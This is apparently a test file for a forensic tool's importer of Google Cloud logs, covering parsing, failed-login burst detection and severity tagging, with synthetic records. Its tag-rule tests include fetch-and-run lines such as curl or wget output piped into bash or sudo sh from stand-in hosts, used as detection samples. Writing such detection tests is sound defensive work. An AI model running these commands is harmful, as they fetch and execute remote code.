import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { readFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gzipSync } from "node:zlib";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { parseCloudActivity } from "../../src/analysis/cloudActivityImport.js";
import { cloudActivityRecordProvider, cloudRecordIdentity } from "../../src/analysis/cloudRecordIdentity.js";
import { holdsOtherGcpLogs } from "../../src/analysis/gcpLogEntry.js";
import { detectImportKind } from "../../src/analysis/importDetect.js";
import { streamProvider } from "../../src/analysis/ingest/cloudStreamProviders.js";
import { openCloudRecordStream } from "../../src/analysis/cloudStreamReader.js";
import { diskKind, streamsCloudImport } from "../../src/routes/importCloudStream.js";
import { applyToForensicEvent, runTagger } from "../../src/analysis/tagger.js";
import { compileText } from "../../src/analysis/taggerStore.js";
import { hasCloudProvenance } from "../../src/analysis/cloudOnlyCase.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";

// Ordinary Google Cloud Logging entries (#4305). Every record is invented.

type Row = Record<string, unknown>;
const tags = compileText(readFileSync(new URL("../../data/tags.yaml", import.meta.url), "utf8"));

let n = 0;
const entry = (log: string, type: string, labels: Row, body: Row): Row => ({
  insertId: `syn${n++}`,
  logName: `projects/proj-syn/logs/${encodeURIComponent(log)}`,
  resource: { type, labels: { project_id: "proj-syn", ...labels } },
  timestamp: `2026-01-02T03:${String(n % 60).padStart(2, "0")}:00Z`,
  ...body,
});
const sql = (textPayload: string, over: Row = {}): Row =>
  entry(
    "cloudsql.googleapis.com/postgres.log",
    "cloudsql_database",
    { database_id: "proj-syn:db-syn" },
    { textPayload, severity: "INFO", ...over },
  );
const POD = {
  cluster_name: "cl-syn",
  namespace_name: "ns-syn",
  pod_name: "pod-syn",
  container_name: "c-syn",
};
const container = (body: Row, labels: Row = {}, log = "stderr"): Row =>
  entry(log, "k8s_container", { ...POD, ...labels }, body);
const audit = (): Row =>
  entry(
    "cloudaudit.googleapis.com/activity",
    "gce_instance",
    {},
    {
      protoPayload: {
        "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
        serviceName: "compute.googleapis.com",
        methodName: "v1.compute.instances.insert",
        authenticationInfo: { principalEmail: "user.synth@corp.example" },
      },
    },
  );
const flow = (): Row =>
  entry(
    "compute.googleapis.com/vpc_flows",
    "gce_subnetwork",
    {},
    {
      jsonPayload: {
        connection: {
          src_ip: "10.0.0.5",
          dest_ip: "203.0.113.9",
          src_port: 50000,
          dest_port: 443,
          protocol: 6,
        },
        reporter: "SRC",
        start_time: "2026-01-02T03:00:00Z",
        end_time: "2026-01-02T03:00:05Z",
      },
    },
  );

const lines = (records: Row[]) => records.map((r) => JSON.stringify(r)).join("\n");
const parse = (records: Row[], opts: object = {}) => parseCloudActivity(lines(records), opts);
const one = (record: Row) => {
  const { events } = parse([record]);
  expect(events).toHaveLength(1);
  return events[0];
};
/** As the analyst sees it: after the shipped tag rules. */
const tagged = (e: object): ForensicEvent => {
  const stored = { relatedFindingIds: [], sourceScreenshots: [], ...e, id: "e1" } as unknown as ForensicEvent;
  const result = runTagger([stored], tags).perEvent.find((r) => r.eventId === "e1");
  return result ? applyToForensicEvent(stored, result) : stored;
};
const FAILED = 'FATAL: password authentication failed for user "user-syn"';
const GRANT = "AUDIT: SESSION,1,1,ROLE,ALTER ROLE,,,ALTER ROLE user-syn SUPERUSER";

describe("the example of the issue", () => {
  const records = [
    sql("connection authorized: user=appuser-syn database=db-syn"),
    sql(FAILED, { severity: "ALERT" }),
    sql(GRANT),
  ];

  it("gives three rows with their messages, and only the grant is raised", () => {
    const rows = parse(records).events.map(tagged);
    expect(rows).toHaveLength(3);
    const by = (text: string) => rows.find((e) => e.description.includes(text));
    expect(by("connection authorized")?.severity).toBe("Info");
    expect(by("password authentication failed")?.severity).toBe("Info");
    expect(by("ALTER ROLE user-syn")).toMatchObject({ severity: "High", asset: "proj-syn:db-syn" });
  });

  it("is detected as a cloud file and names no platform domain as an indicator", () => {
    expect(detectImportKind("export.json", lines(records))).toBe("cloud");
    expect(parse(records).iocs).toEqual([]);
  });
});

describe("each log type keeps its message and machine", () => {
  const vm = { "compute.googleapis.com/resource_name": "vm-syn" };
  it.each<[string, Row, string, string | undefined]>([
    ["container text", container({ textPayload: "started ok" }), "started ok", "pod-syn"],
    [
      "container JSON msg",
      container({ jsonPayload: { msg: "job done", job: "j1" } }, {}, "stdout"),
      "job done — job=j1",
      "pod-syn",
    ],
    [
      "kubelet",
      entry("kubelet", "k8s_node", { node_name: "node-syn" }, { jsonPayload: { MESSAGE: "probe failed" } }),
      "probe failed",
      "node-syn",
    ],
    [
      "container-runtime",
      entry(
        "container-runtime",
        "k8s_node",
        { node_name: "node-syn" },
        { jsonPayload: { MESSAGE: "image pulled" } },
      ),
      "image pulled",
      "node-syn",
    ],
    [
      "Kubernetes event",
      entry(
        "events",
        "k8s_cluster",
        { cluster_name: "cl-syn" },
        {
          jsonPayload: {
            reason: "Killing",
            message: "Stopping container",
            involvedObject: { kind: "Pod", namespace: "ns-syn", name: "pod-syn" },
          },
        },
      ),
      "Pod ns-syn/pod-syn: Killing: Stopping container",
      undefined,
    ],
    [
      "syslog",
      entry(
        "syslog",
        "gce_instance",
        { instance_id: "123" },
        { labels: vm, jsonPayload: { message: "session opened" } },
      ),
      "session opened",
      "vm-syn",
    ],
    [
      "guest agent",
      entry(
        "GCEGuestAgent",
        "gce_instance",
        { instance_id: "123" },
        { labels: { instance_name: "vm-syn" }, jsonPayload: { message: "Updating keys" } },
      ),
      "Updating keys",
      "vm-syn",
    ],
    [
      "serial console",
      entry(
        "serialconsole.googleapis.com/serial_port_1_output",
        "gce_instance",
        { instance_id: "123" },
        { textPayload: "boot" },
      ),
      "boot",
      "instance ID 123",
    ],
    [
      "JSON without a message",
      container({ jsonPayload: { code: 7, path: "/a" } }),
      "code=7, path=/a",
      "pod-syn",
    ],
    [
      "request",
      entry(
        "run.googleapis.com/requests",
        "cloud_run_revision",
        { service_name: "svc-syn" },
        {
          httpRequest: {
            requestMethod: "GET",
            requestUrl: "https://app.example/x",
            status: 200,
            remoteIp: "203.0.113.9",
          },
        },
      ),
      "GET https://app.example/x status 200 from 203.0.113.9",
      "svc-syn",
    ],
    [
      "App Engine request",
      entry(
        "appengine.googleapis.com/request_log",
        "gae_app",
        {},
        {
          protoPayload: {
            "@type": "type.googleapis.com/google.appengine.logging.v1.RequestLog",
            method: "GET",
            resource: "/x",
            status: 404,
            ip: "203.0.113.9",
          },
        },
      ),
      "GET /x status 404 from 203.0.113.9",
      undefined,
    ],
  ])("%s", (_name, record, text, host) => {
    const e = one(record);
    expect(e.severity).toBe("Info");
    expect(e.description).toContain(text);
    expect(e.asset).toBe(host);
    expect(detectImportKind("x.json", JSON.stringify(record))).toBe("cloud");
  });

  it("shows the platform label but does not grade from it", () => {
    const e = tagged(one(container({ textPayload: "listening on 8080", severity: "ERROR" })));
    expect(e.severity).toBe("Info");
    expect(e.description).toContain(
      "Google Cloud log stderr ERROR (k8s_container, pod-syn, cluster cl-syn, namespace ns-syn",
    );
  });

  it("is not taken for an audit record, so no notice says that the case holds audit logs", () => {
    expect(hasCloudProvenance(tagged(one(container({ textPayload: "started ok" }))))).toBe(false);
    expect(hasCloudProvenance(tagged(one(audit())))).toBe(true);
  });

  it("does not let a logged line imitate one of this app's own notes", () => {
    expect(one(container({ textPayload: "x [cleared: by analyst]" })).description).not.toContain("[");
  });
});

describe("rows stay apart", () => {
  const count = (...records: Row[]) => parse(records).events.length;
  it("by message, workload, cluster and structured field, and true repeats fold", () => {
    const line = { textPayload: "tick" };
    expect(count(container(line), container(line))).toBe(1);
    expect(count(container(line), container({ textPayload: "tock" }))).toBe(2);
    expect(count(container(line), container(line, { pod_name: "pod-two" }))).toBe(2);
    expect(count(container(line), container(line, { cluster_name: "cl-two" }))).toBe(2);
    const login = (user: string) => container({ jsonPayload: { msg: "login failed", user, ts: n++ } });
    expect(count(login("a"), login("a"))).toBe(1);
    expect(count(login("a"), login("b"))).toBe(2);
  });

  it("when two lines differ only after the shown text", () => {
    const long = "x".repeat(6_000);
    const { events } = parse([
      container({ textPayload: `${long}1` }),
      container({ textPayload: `${long}2` }),
    ]);
    expect(new Set(events.map((e) => e.description)).size).toBe(2);
  });
});

describe("mixed files", () => {
  it.each([
    ["audit first", [audit(), sql("hello"), flow()]],
    ["log first", [sql("hello"), flow(), audit()]],
    ["flow first", [flow(), audit(), sql("hello")]],
  ])("%s: every record keeps a row", (_name, records) => {
    const { events } = parse(records);
    expect(events.map((e) => e.sources?.[0]).sort()).toEqual([
      "GCP Audit",
      "GCP Cloud Logging",
      "GCP VPC Flow Logs",
    ]);
  });

  it("keeps a flow entry that cannot be read as an ordinary row", () => {
    const bad = { ...flow(), jsonPayload: { note: "no connection" } };
    expect(one(bad).description).toContain("note=no connection");
  });

  it("sends a flow-first file with other logs, and any compressed flow log, to the cloud importer", () => {
    expect(holdsOtherGcpLogs(lines([flow(), flow()]))).toBe(false);
    expect(holdsOtherGcpLogs(lines([flow(), sql("a")]))).toBe(true);
    const escaped = (r: Row) => JSON.stringify(r).replace(/\//g, "\\/");
    expect(holdsOtherGcpLogs([flow(), sql("a")].map(escaped).join("\n"))).toBe(true);
    expect(holdsOtherGcpLogs([flow(), flow()].map(escaped).join("\n"))).toBe(false);
    expect(diskKind("gcpflowlog", true)).toBe("cloud");
    expect(diskKind("gcpflowlog", false)).toBe("gcpflowlog");
    expect(streamsCloudImport(diskKind("gcpflowlog", true), 10, true)).toBe(true);
  });

  it("does not read another service's payload as an audit record, even with a methodName", () => {
    const e = one(
      entry(
        "svc-syn",
        "global",
        {},
        { protoPayload: { "@type": "type.googleapis.com/x.Other", methodName: "m.delete" } },
      ),
    );
    expect(e).toMatchObject({ severity: "Info", sources: ["GCP Cloud Logging"] });
  });

  it("leaves audit, flow-log and other SIEM files with their importer", () => {
    expect(detectImportKind("a.json", lines([audit()]))).toBe("cloud");
    expect(detectImportKind("a.json", lines([flow()]))).toBe("gcpflowlog");
    expect(
      detectImportKind(
        "a.json",
        JSON.stringify({ timestamp: "2026-01-02T03:00:00Z", message: "x", level: "info" }),
      ),
    ).toBe("siem");
  });
});

describe("indicators", () => {
  it("come from the payload values only", () => {
    const { iocs } = parse([
      container({
        jsonPayload: {
          msg: "fetch http://bad.example.net/a",
          client_ip: "203.0.113.9",
          "labels.compute.googleapis.com": "x",
        },
      }),
    ]);
    const values = iocs.map((i) => i.value);
    expect(values).toContain("http://bad.example.net/a");
    expect(values).toContain("203.0.113.9");
    expect(values.filter((v) => v.includes("googleapis"))).toEqual([]);
  });
});

describe("hashes", () => {
  it("are taken where the line calls them one, not from container or trace IDs", () => {
    const id = "ab".repeat(32);
    const file = "cd".repeat(32);
    const { iocs } = parse([
      container({ textPayload: `StopContainer for "${id}" done, trace ${"ef".repeat(16)}, sha256: ${file}` }),
    ]);
    expect(iocs.map((i) => i.value)).toEqual([file]);
  });
});

describe("repeated failed logins", () => {
  const fail = (minute: number, user = "user-syn", host = "203.0.113.9", over: Row = {}): Row =>
    sql(`host=${host} FATAL: password authentication failed for user "${user}"`, {
      timestamp: new Date(Date.UTC(2026, 0, 2, 3, minute)).toISOString(),
      ...over,
    });
  const bursts = (records: Row[]) =>
    parse(records).events.filter((e) => e.description.startsWith("Repeated failed database logins"));

  it("gives one Medium row for one user, in any order", () => {
    const records = [0, 5, 10, 15, 20].map((m) => fail(m));
    for (const list of [records, [...records].reverse()]) {
      const rows = bursts(list);
      expect(rows).toHaveLength(1);
      expect(rows[0]).toMatchObject({
        severity: "Medium",
        mitreTechniques: ["T1110"],
        asset: "proj-syn:db-syn",
      });
      expect(rows[0].description).toContain("5 on proj-syn:db-syn for user user-syn from 203.0.113.9");
    }
  });

  it("gives one row for one address that tried several users", () => {
    const rows = bursts(["a", "b", "c", "d", "e"].map((u, i) => fail(i, u)));
    expect(rows).toHaveLength(1);
    expect(rows[0]).toMatchObject({ srcIp: "203.0.113.9" });
    expect(rows[0].description).toContain("users a, b, c, d, e");
  });

  it("gives none for four failures, for failures hours apart, or for different databases", () => {
    expect(bursts([0, 1, 2, 3].map((m) => fail(m)))).toEqual([]);
    expect(bursts([0, 90, 180, 270, 360].map((m) => fail(m)))).toEqual([]);
    const other = { resource: { type: "cloudsql_database", labels: { database_id: "proj-syn:db-two" } } };
    expect(
      bursts([
        fail(0),
        fail(1),
        fail(2),
        fail(3, undefined, undefined, other),
        fail(4, undefined, undefined, other),
      ]),
    ).toEqual([]);
  });

  const inLog = (log: string, line: string) =>
    [0, 1, 2, 3, 4].map((m) =>
      fail(m, "", "", {
        textPayload: line,
        logName: `projects/proj-syn/logs/cloudsql.googleapis.com%2F${log}`,
      }),
    );
  it.each([
    ["mysql.err", "Access denied for user 'user-syn'@'203.0.113.9' (using password: YES)"],
    ["sqlserver.err", "Login failed for user 'user-syn'. Reason: wrong password. [CLIENT: 203.0.113.9]"],
    [
      "postgres.log",
      'FATAL:  no pg_hba.conf entry for host "203.0.113.9", user "user-syn", database "db-syn"',
    ],
  ])("reads the failure line of %s", (log, line) => {
    expect(bursts(inLog(log, line))).toHaveLength(1);
  });

  it.each([
    ["postgres.log", `STATEMENT:  SELECT 'FATAL: password authentication failed for user "user-syn"'`],
    ["postgres.log", `LOG:  statement: SELECT 'FATAL: password authentication failed for user "user-syn"'`],
    ["postgres.log", 'NOTICE: password authentication failed for user "user-syn"'],
    ["mysql-general.log", "SELECT \"Access denied for user 'user-syn'@'203.0.113.9'\""],
  ])("does not count a statement in %s that quotes one: %s", (log, line) => {
    expect(bursts(inLog(log, line))).toEqual([]);
  });
});

describe("the tag rules", () => {
  const grade = (record: Row) => tagged(one(record)).severity;
  it.each([
    ["CREATE USER", "LOG: statement: CREATE USER user-syn WITH LOGIN SUPERUSER", "High"],
    ["Cloud SQL's own superuser role", "LOG: statement: GRANT cloudsqlsuperuser TO user_syn", "High"],
    ["NOSUPERUSER", "LOG: statement: ALTER ROLE user-syn NOSUPERUSER", "Info"],
    ["a statement that failed", "STATEMENT:  ALTER ROLE user-syn SUPERUSER", "Info"],
    [
      "Google's own account",
      "db=postgres,user=cloudsqladmin LOG: statement: CREATE ROLE x SUPERUSER",
      "Info",
    ],
  ])("superuser grant: %s", (_name, line, severity) => expect(grade(sql(line))).toBe(severity));

  it.each([
    ["curl", "+ curl -s http://203.0.113.9/a.sh | bash", "Medium"],
    ["wget to sh", "wget -qO- https://bad.example.net/x | sudo /bin/sh", "Medium"],
    ["a plain download", "curl -s https://app.example/health", "Info"],
    ["a pipe to another tool", "curl -s https://app.example/x | jq .", "Info"],
  ])("download to a shell: %s", (_name, line, severity) => {
    expect(grade(container({ textPayload: line }))).toBe(severity);
    expect(grade(sql(line))).toBe("Info");
  });
});

describe("row limits", () => {
  beforeEach(() => vi.stubEnv("DFIR_MAX_EVENTS", ""));
  afterEach(() => vi.unstubAllEnvs());
  const many = (count: number) =>
    Array.from({ length: count }, (_, i) => container({ textPayload: `line ${i}` }));

  it("keeps every different line past the ordinary cap, and follows a limit the operator set", () => {
    expect(parse(many(2_500)).events).toHaveLength(2_500);
    vi.stubEnv("DFIR_MAX_EVENTS", "100");
    const capped = parse([...many(300), audit()]);
    expect(capped.events.filter((e) => e.sources?.[0] === "GCP Cloud Logging")).toHaveLength(100);
    expect(capped.events.some((e) => e.sources?.[0] === "GCP Audit")).toBe(true);
    expect(capped.kept).toBe(101);
  });
});

describe("an entry with no payload (#4328)", () => {
  const empty = (labels: Row = {}, over: Row = {}): Row =>
    entry("events-syn", "k8s_cluster", { cluster_name: "cl-syn" }, { labels, ...over });
  const without = (rec: Row, ...keys: string[]): Row =>
    Object.fromEntries(Object.entries(rec).filter(([k]) => !keys.includes(k)));

  it("is detected as a cloud file, alone, in a list and in lines", () => {
    const rec = empty({ team: "blue" });
    for (const text of [
      JSON.stringify(rec),
      JSON.stringify([rec]),
      `${JSON.stringify(rec)}\n${JSON.stringify(empty())}`,
    ])
      expect(detectImportKind("x.json", text)).toBe("cloud");
  });

  it("gives an Info row that says so and shows the labels", () => {
    const { events } = parseCloudActivity(JSON.stringify([empty({ team: "blue", tier: "web" })]));
    expect(events).toHaveLength(1);
    expect(events[0].severity).toBe("Info");
    expect(events[0].description).toContain("Google Cloud log events-syn (k8s_cluster");
    expect(events[0].description).toContain("(empty entry) — labels: team=blue, tier=web");
    expect(parseCloudActivity(JSON.stringify([empty()])).events[0].description).toMatch(/\(empty entry\)$/);
  });

  it("keeps entries with different labels apart and folds true repeats", () => {
    const rows = [empty({ team: "blue" }), empty({ team: "red" }), empty({ team: "red" })];
    const { events } = parseCloudActivity(JSON.stringify(rows));
    expect(events.map((e) => e.count ?? 1).sort()).toEqual([1, 2]);
  });

  it("needs a log name, a resource type, and a time or an id", () => {
    const claimed = (rec: Row): boolean => detectImportKind("x.json", JSON.stringify([rec])) === "cloud";
    expect(claimed(empty({}, { textPayload: null, jsonPayload: null }))).toBe(true);
    expect(claimed(without(empty(), "timestamp"))).toBe(true);
    expect(claimed(without(empty(), "insertId"))).toBe(true);
    expect(
      claimed(without(empty({}, { receiveTimestamp: "2026-01-02T03:00:00Z" }), "timestamp", "insertId")),
    ).toBe(true);
    expect(claimed(without(empty(), "timestamp", "insertId"))).toBe(false);
    expect(claimed(without(empty(), "resource"))).toBe(false);
    expect(claimed(empty({}, { logName: "app.log" }))).toBe(false);
    // A payload we cannot read is not "no payload".
    expect(claimed(empty({}, { jsonPayload: 7 }))).toBe(false);
  });

  it("is kept in a mixed file, also under an audit log name", () => {
    const nameless = without(audit(), "protoPayload");
    const { events } = parseCloudActivity(JSON.stringify([audit(), empty(), nameless, sql("LOG: ready")]));
    expect(events.filter((e) => e.description.includes("(empty entry)"))).toHaveLength(2);
    expect(events).toHaveLength(4);
  });

  it("leaves an entry with an empty message as it was", () => {
    const { events } = parseCloudActivity(
      JSON.stringify([container({ textPayload: "", labels: { team: "blue" } })]),
    );
    expect(events[0].description).toMatch(/\(empty entry\)$/);
  });

  it("has the identity of an ordinary Google entry", () => {
    const rec = empty();
    expect(cloudActivityRecordProvider(without(rec, "insertId"))).toBe("gcp");
    const key = (r: Row): string => cloudRecordIdentity("gcp", r).key;
    expect(key(rec)).toBe(key({ ...rec }));
    expect(key(rec)).not.toBe(key({ ...rec, logName: "projects/proj-syn/logs/other-syn" }));
  });
});

describe("record identity", () => {
  const id = (r: Row) => cloudRecordIdentity(cloudActivityRecordProvider(r), r);
  it("names the log of an ordinary entry, and leaves an audit record's as it was", () => {
    const a = container({ textPayload: "x" }, {}, "stdout");
    expect(id(a).key).not.toBe(id({ ...a, logName: "projects/proj-syn/logs/stderr" }).key);
    const rec = audit();
    expect(id(rec).key).toBe(`gcp|proj-syn|${String(rec.timestamp)}|${String(rec.insertId)}`);
  });
  it("hashes an entry with no insertId as a Google record", () => {
    const { insertId: _drop, ...rest } = container({ textPayload: "x" });
    expect(cloudActivityRecordProvider(rest)).toBe("gcp");
    expect(id(rest).hashIdentified).toBe(true);
  });
});

describe("the streamed import", () => {
  let dir = "";
  beforeEach(async () => void (dir = await mkdtemp(join(tmpdir(), "gcp-log-"))));
  afterEach(() => rm(dir, { recursive: true, force: true }));

  it("maps the same rows, and counts failed logins across batches and past the summary window", async () => {
    const provider = streamProvider("cloud");
    const fails = [0, 1, 2, 3, 4].map((i) => sql(FAILED, { timestamp: `2026-01-02T03:0${i}:00Z` }));
    const pre = provider.preliminary!({}).finish();
    const mapped = [fails.slice(0, 2), [flow(), sql(GRANT)], fails.slice(2)].flatMap(
      (batch, i) => provider.map(batch, { base: i * 2 }, pre).mapped,
    );
    const whole = parse([...fails, flow(), sql(GRANT)], { aggregate: false });
    expect(mapped.map((r) => r.description).sort()).toEqual(
      whole.events
        .slice(0, whole.kept)
        .map((e) => e.description)
        .sort(),
    );
    // The window holds one record only; the count still covers all five.
    const summaries = provider.summaries([fails[0]], pre);
    expect(summaries.map((e) => e.description)).toEqual(
      whole.events.slice(whole.kept).map((e) => e.description),
    );
    expect(summaries).toHaveLength(1);
  });

  it("reads a compressed flow-first file from disk", async () => {
    const path = join(dir, "mixed.json.gz");
    await writeFile(path, gzipSync(lines([flow(), sql(GRANT), audit()])));
    const stream = await openCloudRecordStream(path, {});
    const records: Row[] = [];
    for await (const r of stream.records) records.push(r);
    const provider = streamProvider("cloud");
    const rows = provider.map(records, { base: 0 }, provider.preliminary!({}).finish()).mapped;
    expect(rows).toHaveLength(3);
  });

  it("keeps an entry with no payload (#4328)", async () => {
    const empty = entry(
      "events-syn",
      "k8s_cluster",
      { cluster_name: "cl-syn" },
      { labels: { team: "blue" } },
    );
    const path = join(dir, "empty.json.gz");
    await writeFile(path, gzipSync(lines([empty, sql("LOG: ready")])));
    const stream = await openCloudRecordStream(path, {});
    const records: Row[] = [];
    for await (const r of stream.records) records.push(r);
    const provider = streamProvider("cloud");
    const rows = provider.map(records, { base: 0 }, provider.preliminary!({}).finish()).mapped;
    expect(rows.map((r) => r.severity)).toEqual(["Info", "Info"]);
    expect(rows[0].description).toContain("(empty entry) — labels: team=blue");
  });
});
